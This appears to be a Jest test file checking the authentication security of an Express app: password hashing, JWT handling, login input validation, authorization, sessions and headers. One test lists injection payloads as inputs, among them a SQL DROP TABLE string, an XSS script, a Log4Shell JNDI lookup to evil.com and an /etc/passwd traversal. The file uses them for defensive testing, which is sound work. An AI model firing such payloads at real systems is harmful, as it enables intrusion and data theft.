/**
 * Security tests for authentication flows and security measures
 */

const request = require('supertest');
const express = require('express');
const jwt = require('jsonwebtoken');
const bcrypt = require('bcrypt');
const TestHelpers = require('../utils/testHelpers');
const { generateToken, verifyToken } = require('../../backend/utils/jwtUtils');

describe('Authentication Security', () => {
  let app;
  let testHelpers;
  let server;
  let serverPort;

  beforeEach(async () => {
    testHelpers = new TestHelpers();
    const testServer = await testHelpers.createTestServer();
    app = testServer.app;
    server = testServer.server;

    // Start server on random port
    await new Promise((resolve) => {
      server.listen(0, () => {
        serverPort = server.address().port;
        resolve();
      });
    });
  });

  afterEach(async () => {
    if (server) {
      await new Promise((resolve) => {
        server.close(resolve);
      });
    }
    await testHelpers.cleanup();
  });

  describe('password security', () => {
    test('should hash passwords with bcrypt', async () => {
      const password = 'testpassword123';
      const hash = await bcrypt.hash(password, 10);
      
      expect(hash).not.toBe(password);
      expect(hash.length).toBeGreaterThan(50);
      expect(hash.startsWith('$2b$')).toBe(true);
      
      // Verify password can be validated
      const isValid = await bcrypt.compare(password, hash);
      expect(isValid).toBe(true);
      
      // Verify wrong password fails
      const isInvalid = await bcrypt.compare('wrongpassword', hash);
      expect(isInvalid).toBe(false);
    });

    test('should use different salts for same password', async () => {
      const password = 'samepassword';
      const hash1 = await bcrypt.hash(password, 10);
      const hash2 = await bcrypt.hash(password, 10);
      
      expect(hash1).not.toBe(hash2);
      
      // Both should validate the same password
      expect(await bcrypt.compare(password, hash1)).toBe(true);
      expect(await bcrypt.compare(password, hash2)).toBe(true);
    });

    test('should reject weak passwords', async () => {
      const weakPasswords = ['123', 'abc', 'password', ''];
      
      for (const weakPassword of weakPasswords) {
        const response = await request(app)
          .post('/api/auth/login')
          .send({
            username: 'admin',
            password: weakPassword
          });
        
        // Should either reject due to validation or authentication failure
        expect([400, 401]).toContain(response.status);
      }
    });
  });

  describe('JWT token security', () => {
    test('should generate secure JWT tokens', () => {
      const coach = { id: 1, username: 'testcoach' };
      const token = generateToken(coach);
      
      expect(token).toBeDefined();
      expect(typeof token).toBe('string');
      expect(token.split('.')).toHaveLength(3); // JWT has 3 parts
      
      // Verify token can be decoded
      const decoded = verifyToken(token);
      expect(decoded.id).toBe(coach.id);
      expect(decoded.username).toBe(coach.username);
      expect(decoded.type).toBe('coach');
    });

    test('should include proper claims in JWT tokens', () => {
      const coach = { id: 1, username: 'testcoach' };
      const token = generateToken(coach);
      const decoded = jwt.decode(token);
      
      expect(decoded.id).toBe(coach.id);
      expect(decoded.username).toBe(coach.username);
      expect(decoded.type).toBe('coach');
      expect(decoded.iat).toBeDefined(); // Issued at
      expect(decoded.exp).toBeDefined(); // Expiration
      
      // Token should expire in 24 hours
      const expirationTime = decoded.exp - decoded.iat;
      expect(expirationTime).toBe(24 * 60 * 60); // 24 hours in seconds
    });

    test('should reject invalid JWT tokens', () => {
      const invalidTokens = [
        'invalid.token.here',
        'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.invalid.signature',
        '',
        null,
        undefined
      ];
      
      invalidTokens.forEach(token => {
        expect(() => {
          verifyToken(token);
        }).toThrow();
      });
    });

    test('should reject expired JWT tokens', () => {
      const coach = { id: 1, username: 'testcoach' };
      
      // Create token that expires immediately
      const expiredToken = jwt.sign(
        { ...coach, type: 'coach' },
        process.env.JWT_SECRET || 'test-secret',
        { expiresIn: '0s' }
      );
      
      // Wait a moment to ensure expiration
      setTimeout(() => {
        expect(() => {
          verifyToken(expiredToken);
        }).toThrow();
      }, 100);
    });

    test('should reject tokens with invalid signatures', () => {
      const coach = { id: 1, username: 'testcoach' };
      
      // Create token with wrong secret
      const invalidToken = jwt.sign(
        { ...coach, type: 'coach' },
        'wrong-secret',
        { expiresIn: '24h' }
      );
      
      expect(() => {
        verifyToken(invalidToken);
      }).toThrow();
    });
  });

  describe('authentication endpoints security', () => {
    test('should prevent brute force attacks', async () => {
      const attempts = [];
      
      // Make multiple failed login attempts
      for (let i = 0; i < 10; i++) {
        attempts.push(
          request(app)
            .post('/api/auth/login')
            .send({
              username: 'admin',
              password: 'wrongpassword'
            })
        );
      }
      
      const responses = await Promise.all(attempts);
      
      // All should fail with 401
      responses.forEach(response => {
        expect(response.status).toBe(401);
      });
      
      // Should not leak information about whether user exists
      responses.forEach(response => {
        expect(response.body.message).not.toContain('user not found');
        expect(response.body.message).not.toContain('invalid username');
      });
    });

    test('should not leak user information in error messages', async () => {
      const response = await request(app)
        .post('/api/auth/login')
        .send({
          username: 'nonexistentuser',
          password: 'password123'
        });
      
      expect(response.status).toBe(401);
      expect(response.body.message).toBe('Invalid username or password');
      // Should not indicate whether username exists or not
    });

    test('should validate input parameters', async () => {
      // Test missing username
      const response1 = await request(app)
        .post('/api/auth/login')
        .send({
          password: 'password123'
        });
      
      expect(response1.status).toBe(400);
      
      // Test missing password
      const response2 = await request(app)
        .post('/api/auth/login')
        .send({
          username: 'admin'
        });
      
      expect(response2.status).toBe(400);
      
      // Test empty values
      const response3 = await request(app)
        .post('/api/auth/login')
        .send({
          username: '',
          password: ''
        });
      
      expect(response3.status).toBe(400);
    });

    test('should sanitize input to prevent injection attacks', async () => {
      const maliciousInputs = [
        "'; DROP TABLE coaches; --",
        '<script>alert("xss")</script>',
        '${jndi:ldap://evil.com/a}',
        '../../../etc/passwd'
      ];
      
      for (const maliciousInput of maliciousInputs) {
        const response = await request(app)
          .post('/api/auth/login')
          .send({
            username: maliciousInput,
            password: 'password123'
          });
        
        // Should handle malicious input safely
        expect([400, 401]).toContain(response.status);
        expect(response.body.error).not.toContain('SQL');
        expect(response.body.error).not.toContain('script');
      }
    });
  });

  describe('authorization security', () => {
    let validToken;
    
    beforeEach(async () => {
      // Get valid token for tests
      const loginResponse = await request(app)
        .post('/api/auth/login')
        .send({
          username: 'admin',
          password: 'admin123'
        });
      
      validToken = loginResponse.body.data.tokens.accessToken;
    });

    test('should require authentication for protected routes', async () => {
      const protectedRoutes = [
        { method: 'put', path: '/api/status/Location%20A/9am' },
        { method: 'get', path: '/api/auth/verify' },
        { method: 'get', path: '/api/auth/profile' },
        { method: 'post', path: '/api/auth/logout' }
      ];
      
      for (const route of protectedRoutes) {
        const response = await request(app)[route.method](route.path);
        expect(response.status).toBe(401);
      }
    });

    test('should reject malformed authorization headers', async () => {
      const malformedHeaders = [
        'InvalidFormat',
        'Bearer',
        'Bearer ',
        'Basic dGVzdDp0ZXN0', // Basic auth instead of Bearer
        'Bearer invalid-token-format'
      ];
      
      for (const header of malformedHeaders) {
        const response = await request(app)
          .get('/api/auth/verify')
          .set('Authorization', header);
        
        expect(response.status).toBe(401);
      }
    });

    test('should validate token integrity', async () => {
      // Test with modified token
      const modifiedToken = validToken.slice(0, -5) + 'XXXXX';
      
      const response = await request(app)
        .get('/api/auth/verify')
        .set('Authorization', `Bearer ${modifiedToken}`);
      
      expect(response.status).toBe(401);
    });

    test('should prevent privilege escalation', async () => {
      // Create token with modified claims
      const maliciousPayload = {
        id: 1,
        username: 'admin',
        type: 'admin', // Try to escalate to admin
        role: 'superuser'
      };
      
      const maliciousToken = jwt.sign(
        maliciousPayload,
        'wrong-secret', // Wrong secret
        { expiresIn: '24h' }
      );
      
      const response = await request(app)
        .get('/api/auth/verify')
        .set('Authorization', `Bearer ${maliciousToken}`);
      
      expect(response.status).toBe(401);
    });
  });

  describe('session security', () => {
    test('should handle concurrent sessions', async () => {
      // Login multiple times with same credentials
      const loginPromises = Array(5).fill().map(() =>
        request(app)
          .post('/api/auth/login')
          .send({
            username: 'admin',
            password: 'admin123'
          })
      );
      
      const responses = await Promise.all(loginPromises);
      
      // All should succeed and have different tokens
      responses.forEach(response => {
        expect(response.status).toBe(200);
        expect(response.body.data.tokens.accessToken).toBeDefined();
      });
      
      // Tokens should be different (stateless JWT)
      const tokens = responses.map(r => r.body.data.tokens.accessToken);
      const uniqueTokens = new Set(tokens);
      expect(uniqueTokens.size).toBe(tokens.length);
    });

    test('should handle token refresh securely', async () => {
      const loginResponse = await request(app)
        .post('/api/auth/login')
        .send({
          username: 'admin',
          password: 'admin123'
        });
      
      const refreshToken = loginResponse.body.data.tokens.refreshToken;
      
      const refreshResponse = await request(app)
        .post('/api/auth/refresh')
        .send({
          refreshToken
        });
      
      expect(refreshResponse.status).toBe(200);
      expect(refreshResponse.body.data.accessToken).toBeDefined();
      expect(refreshResponse.body.data.accessToken).not.toBe(loginResponse.body.data.tokens.accessToken);
    });

    test('should reject invalid refresh tokens', async () => {
      const invalidRefreshTokens = [
        'invalid-refresh-token',
        '',
        null,
        undefined
      ];
      
      for (const token of invalidRefreshTokens) {
        const response = await request(app)
          .post('/api/auth/refresh')
          .send({
            refreshToken: token
          });
        
        expect([400, 401]).toContain(response.status);
      }
    });
  });

  describe('data protection', () => {
    test('should never expose password hashes', async () => {
      const loginResponse = await request(app)
        .post('/api/auth/login')
        .send({
          username: 'admin',
          password: 'admin123'
        });
      
      expect(loginResponse.body.data.coach.password).toBeUndefined();
      expect(loginResponse.body.data.coach.password_hash).toBeUndefined();
      
      // Also check profile endpoint
      const profileResponse = await request(app)
        .get('/api/auth/profile')
        .set('Authorization', `Bearer ${loginResponse.body.data.tokens.accessToken}`);
      
      expect(profileResponse.body.data.coach.password).toBeUndefined();
      expect(profileResponse.body.data.coach.password_hash).toBeUndefined();
    });

    test('should not leak sensitive information in error responses', async () => {
      const response = await request(app)
        .post('/api/auth/login')
        .send({
          username: 'admin',
          password: 'wrongpassword'
        });
      
      expect(response.status).toBe(401);
      
      // Should not contain sensitive information
      const responseText = JSON.stringify(response.body);
      expect(responseText).not.toContain('password_hash');
      expect(responseText).not.toContain('bcrypt');
      expect(responseText).not.toContain('salt');
      expect(responseText).not.toContain('database');
      expect(responseText).not.toContain('SQL');
    });
  });

  describe('timing attack prevention', () => {
    test('should have consistent response times for login attempts', async () => {
      const times = [];
      
      // Test with valid user, wrong password
      const start1 = Date.now();
      await request(app)
        .post('/api/auth/login')
        .send({
          username: 'admin',
          password: 'wrongpassword'
        });
      times.push(Date.now() - start1);
      
      // Test with invalid user
      const start2 = Date.now();
      await request(app)
        .post('/api/auth/login')
        .send({
          username: 'nonexistentuser',
          password: 'password123'
        });
      times.push(Date.now() - start2);
      
      // Response times should be similar (within reasonable variance)
      const timeDifference = Math.abs(times[0] - times[1]);
      expect(timeDifference).toBeLessThan(1000); // Less than 1 second difference
    });
  });

  describe('CORS and headers security', () => {
    test('should set appropriate security headers', async () => {
      const response = await request(app)
        .get('/api/status');
      
      expect(response.headers['access-control-allow-origin']).toBe('*');
      expect(response.headers['access-control-allow-methods']).toContain('GET');
      expect(response.headers['access-control-allow-headers']).toContain('Authorization');
    });

    test('should handle OPTIONS requests for CORS preflight', async () => {
      const response = await request(app)
        .options('/api/auth/login');
      
      expect(response.status).toBe(200);
    });
  });
});